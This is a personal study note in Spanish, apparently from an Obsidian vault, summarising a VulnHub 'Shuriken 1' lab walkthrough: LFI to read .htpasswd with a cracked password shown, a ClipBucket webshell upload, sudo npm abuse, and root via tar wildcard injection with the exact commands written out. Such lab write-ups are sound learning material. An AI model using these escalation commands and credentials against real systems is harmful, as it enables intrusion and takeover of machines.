---
tipo: fuente
autor: "VulnHub"
url: "https://www.vulnhub.com/entry/shuriken-node-1,757/"
formato: máquina
leido: 
aliases:
  - VulnHub Shuriken 1
  - Shuriken 1
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnhub-shuriken1

## De qué va

Máquina **Shuriken 1** de VulnHub (Linux, Media). Cadena **web → root** con cuatro eslabones: **LFI** filtra `.htpasswd`, **ClipBucket** da upload, **sudo npm** da el lateral, y el root es **wildcard injection en `tar`**.

## Cadena en una línea

`/js` (con `js-beautify`) revela vhosts `shuriken.local`/`broadcast.shuriken.local` → `index.php?referer=` **LFI** (`php://filter`) → leo `/etc/apache2/.htpasswd` → crack `developers:9972761drmfsls` → **ClipBucket 4.0** en `broadcast` (autenticado) → upload por `beats_uploader.php` → `www-data` → `sudo -u server-management npm` (**GTFOBins**) → cron root `backupsrv.sh` hace `tar czf ... *` en mi `Documents` → **wildcard injection** → `chmod u+s /bin/bash` → `root`.

## Foothold — LFI → ClipBucket upload

> **Técnica:** [[MOC - File inclusion]] · [[LFI wrappers - matriz de referencia]] · [[ClipBucket - upload autenticado a RCE]] · [[Fuzzing de subdominios y vhosts - matriz de referencia]]
>
> 1. Los `.js` (ofuscados → `js-beautify`) filtran vhosts. `index.php?referer=` es **LFI**; con `php://filter` leo config de Apache y `/etc/apache2/.htpasswd` → hash `developers` → `john --format=md5crypt` → `9972761drmfsls`.
> 2. **ClipBucket 4.0** en `broadcast` (auth `developers:...`): subo webshell por `actions/beats_uploader.php` y la ejecuto en `CB_BEATS_UPLOAD_DIR`.
> 3. **Confirma:** reverse shell `www-data`.

^foothold

## Lateral — sudo npm

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[Sudo - abuso de binario permitido (GTFOBins)]]
>
> 1. `sudo -l` → `(server-management) NOPASSWD: /usr/bin/npm`.
> 2. `package.json` con `"build": "bash /tmp/check.sh"` + `sudo -u server-management npm run-script build`.
> 3. **Confirma:** shell `server-management`; `user.txt`.

^lateral

## Root — wildcard injection en tar

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (cron) · [[Wildcard injection en tar]] · [[pspy]]
>
> 1. `/etc/crontab` → root corre `backupsrv.sh`: `cd /home/server-management/Documents; tar czf ... *`.
> 2. El `*` pasa mis archivos como flags de `tar`:
>    ```bash
>    cd ~/Documents
>    echo 'chmod u+s /bin/bash' > demo.sh
>    touch -- --checkpoint=1 '--checkpoint-action=exec=sh demo.sh'
>    ```
> 3. **Confirma:** `bash -p` → root.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Wildcard injection en tar]] · [[Sudo - abuso de binario permitido (GTFOBins)]] · [[ClipBucket - upload autenticado a RCE]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnhub-shuriken1`)
- [ ] Candidato a zettel: **wildcard injection en `tar`** — `tar ... *` sobre un dir que controlás → `--checkpoint-action=exec=` ejecuta tu script. Enlace naranja arriba. Hermano de `chown`/`rsync` wildcard.
- [ ] Candidato a fila de matriz (`[[Sudo - abuso de binario permitido (GTFOBins)]]`): **`npm run-script`** como vector de sudo.

## Notas

Cadena de 4 pasos muy didáctica. El root es la **wildcard injection en `tar`** canónica: un cron de root que hace `tar czf dest *` dentro de un dir escribible por vos → creás archivos que `tar` interpreta como opciones (`--checkpoint-action=exec=`). El lateral (`sudo npm`) y el foothold (ClipBucket) son filas de matriz.
